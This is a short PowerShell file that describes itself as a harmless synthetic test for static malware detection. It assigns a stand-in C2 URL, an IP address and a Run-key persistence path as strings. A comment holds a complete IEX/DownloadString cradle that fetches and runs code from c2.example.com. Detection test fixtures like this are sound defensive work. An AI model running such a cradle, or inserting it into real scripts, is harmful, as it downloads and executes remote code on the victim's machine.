# Synthetic Harmless Test Script for Static Detection Demo (DOES NOT EXECUTE ANYTHING)
# Triggers: Generic_PowerShell_Download_Cradle + IOC extraction
Write-Output "Synthetic static analysis test marker"
$url = "http://c2.example.com/stage2/payload.bin"
$backup_ip = "198.51.100.42"
$reg = "HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Run\DemoTest"
# Pattern strings inspected statically:
# powershell -NoProfile -Command "IEX (New-Object Net.WebClient).DownloadString('http://c2.example.com/check')"
